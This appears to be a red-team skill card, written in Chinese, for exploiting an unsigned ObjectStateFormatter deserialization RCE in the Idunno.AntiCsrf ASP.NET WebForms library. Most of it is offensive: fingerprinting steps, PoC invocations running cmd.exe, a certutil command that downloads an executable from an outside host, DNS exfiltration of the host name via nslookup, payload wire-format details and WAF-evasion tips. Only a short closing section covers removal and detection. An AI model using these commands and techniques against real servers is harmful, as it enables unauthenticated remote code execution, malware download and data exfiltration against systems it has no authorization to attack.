---
name: idunno-anticsrf-objectstateformatter-rce
aliases: ["cookie是GUID隐藏域wE开头", "ASP.NET那套反序列化", "cookie是个GUID那种站", "隐藏域里带wE开头的值", "视图状态没签名能打反序列化"]
description: "Use when ASP.NET WebForms 页面 Set-Cookie 是 GUID 且隐藏域值以 /wE 开头：Idunno.AntiCsrf 无签名 ObjectStateFormatter 反序列化 RCE。"
version: 1.0.0
revision_date: 2026-11-24
license: MIT
category: redteam
tags: [aspnet, webforms, iis, w3wp, idunno, anticsrf, objectstateformatter, losformatter, cve-2026-131914, ysoserial, typeconfusedelegate, we-prefix-hidden-field, unsigned-viewstate, no-mac-objectstateformatter]
---

# Idunno.AntiCsrf — 无签名 ObjectStateFormatter 反序列化 RCE（CVE-2026-131914）

CVSS 4.0 **9.3** `AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H`，CWE-502。Mandiant 编号 **MNDT-2026-0048**，**在野利用**。库 0.9.1.0（2008 年 release，项目已死，无补丁）。

## 一、指纹（不用扫目录，看响应头/表单就够）

对一个 `.aspx` 页面发 GET，同时满足两条即命中：

1. `Set-Cookie` 里有 `<name>=<8-4-4-4-12 GUID>;` 且带 `HttpOnly`（cookie 名默认 `__CSRFCOOKIE`，可在 `Web.config <csrfSettings>` 改）。
2. HTML 里有隐藏域，值以 `/wE` 开头（LosFormatter 魔数 base64）：

```html
<input type="hidden" name="__CSRFTOKEN" id="__CSRFTOKEN" value="/wEy6hEAAQAAAP////8BAAAAAAAAAAwCAAAASVN5c3RlbSw..." />
```

字段名默认 `__CSRFTOKEN`。两个都能改，所以**以页面实际回显为准**，别硬编码。

## 二、机制（官方 2008 build 的 IL，Mandiant 已核 hash `da1efcfed182597ee946a9ef2895dfdfeab2bdff16855aeef01656d8158ead06`）

`AntiCsrfModule.PreRequestHandlerExecute` 在**页面处理之前**执行：

```text
IL_014b:  newobj  System.Web.UI.ObjectStateFormatter::.ctor()
IL_016e:  callvirt System.Web.UI.ObjectStateFormatter::Deserialize(string)
```

门只有两条：`Request.Cookies[cookieName]` 非空、`Request.Form[formFieldName]` 非空。**没有 MAC、没有签名、没有类型白名单**，`GuidTryParse` 要到更晚的 `PagePreRender` 才跑 → `Cookie: __CSRFCOOKIE=1` 就能过。

后果：任何 `ObjectStateFormatter`/`LosFormatter`  gadget（ysoserial.net 全家）在 `w3wp.exe` 里跑，**不需要登录**（只要那个 aspx 页面匿名可达）。

## 二·补、第二份独立 PoC（l0lsec，`vuln_find` 自动拉到 `_auto-poc/`）

- 自带 MS-NRBF 构造器，**不需要 ysoserial.net**；两种 gadget：`TypeConfuseDelegate`（只需 mscorlib+System，默认可用）、`TextFormattingRunProperties`（XAML ObjectDataProvider，需 GAC 里有 `Microsoft.PowerShell.Editor 3.0`）。
- **`web.config` 没有 `<csrfSettings>` 时 setter bug 把表单字段名改成 `RaiseException`**；该脚本默认**同时发 `__CSRFTOKEN` 和 `RaiseException`**——手工打不动先试这个。
- `Process.Start` 是异步调用：命令执行完全盲、不会拖慢响应；成败只能用 OOB（DNS/HTTP）或可观测副作用证明。
- 带 `scan` 模式：跟随跳转、爬链接、可挂爆破字典、自动指纹识别；根因编号 Mandiant **MNDT-2026-0048**。

## 三、打（dinosn/cve-2026-131914-poc，纯 stdlib，自带 payload builder）

```bash
# 1) 命令执行（默认 cmd.exe；结果自己带出来，响应一定是 500）
python3 poc.py --target https://host/default.aspx \
  --cmd 'C:\Windows\System32\cmd.exe /c whoami > C:\Windows\Temp\o.txt'

# 2) 盲打确认（DNS 带主机名）
python3 poc.py --target https://host/default.aspx --oob abc123.oast.pro --oob-label web1
# 目标执行: cmd.exe /c nslookup web1.%COMPUTERNAME%.abc123.oast.pro

# 3) 只出 payload 不发
python3 poc.py --target https://host/x.aspx --cmd 'C:\Windows\System32\cmd.exe /c certutil -urlcache -f http://A/p.exe C:\Windows\Temp\p.exe' --dry-run
```

脚本行为（读源码确认）：

- 1 次 GET 自动取 cookie 名与字段名（正则：GUID cookie + `value="/wE..."` 的 hidden input），再 1 次 POST。
- payload 模板是 `ysoserial.exe -f losformatter -g TypeConfuseDelegate --rawcmd -c "C:\FILE.exe ARGS"` 的产物，脚本内部把两个占位串按 **7-bit 长度前缀** 替换（自实现 `read7/write7`，有 selftest：模板 round-trip + 5000 字节参数）。
- 外层结构：`FF 01 32` + 7-bit 长度 + BinaryFormatter 流，再 base64 —— 就是 `ObjectStateFormatter` 认的 wire format。
- Gadget 语义：`SortedSet<string>` + 类型混淆的比较委托 → 比较第二个元素时调 `Process.Start(Items[1], Items[0])`，即 **Items[1]=可执行文件、Items[0]=参数**。
- 目标必须 **CLR 4.x（.NET Framework 4.x）full trust**；模板里 mscorlib 是 `4.0.0.0`。

## 四、判据

- **L1（库在）**：GET 命中上面的 cookie+hidden 组合。
- **L2（sink 可达）**：POST 后返回 500 且响应体含 `Idunno.AntiCsrf`、`PotentialCsrfException`、`Could not load type`、`Parser Error`、`Runtime Error` 之一（脚本 `HINTS` 元组就是这五个）。
- **L3（执行成功）**：OOB DNS 收到 `<label>.<COMPUTERNAME>.<domain>`，或 `--cmd` 写的文件被带出。**500 是正常现象**，别拿状态码判成败。

## 五、坑

- POST 走 `application/x-www-form-urlencoded`，payload 是字段值；不要 multipart。
- 有 WAF 时 base64 里的 `/`,`+`,`=` 会被误杀 → URL 编码后逐段放行，或分块。
- 目标站点若启用 `customErrors="On"`，500 页面是通用错误页，L2 的 HINTS 看不到 → 直接靠 L3 OOB。
- 只影响**匿名可达**的 aspx（或允许匿名访问的 handler）；登录墙后面的页面要另找入口。
- 现代 .NET（Core / 4.8 硬化 + `machineKey` 校验）不走这条；这是老 WebForms + 这个库的组合。
- 同族不同库：`ObjectStateFormatter` 直连的 ViewState 有 MAC（`EnableViewStateMac`），这条是**第三方库自己 new 的无 MAC 实例**，别混。

## 六、修与清

- 无补丁。删 `Idunno.AntiCsrf.dll`，清 `Web.config` 的 `<httpModules>/<modules>`、`<configSections>`、`<csrfSettings>`、`ISuppressCsrfCheck`；换 `AntiForgery`/`IAntiforgery`。怀疑被打过就轮换 `machineKey`。
- 防守检测：w3wp 里 `cmd.exe`/`powershell.exe` 子进程、POST 到 aspx 且 body 含 `__CSRFTOKEN=%2FwE`、500 后紧跟 DNS 查询。

## 七、相关卡

`aspnet-viewstate-hunt`（ViewState 只签不加密、trace.axml/elmah）、`hunt-deserialization`（.NET gadget 全家）、`php-framework-debug-leak-pentest` 不相关；.NET 站点先跑 `aspnet-webforms-blackbox` 定框架。
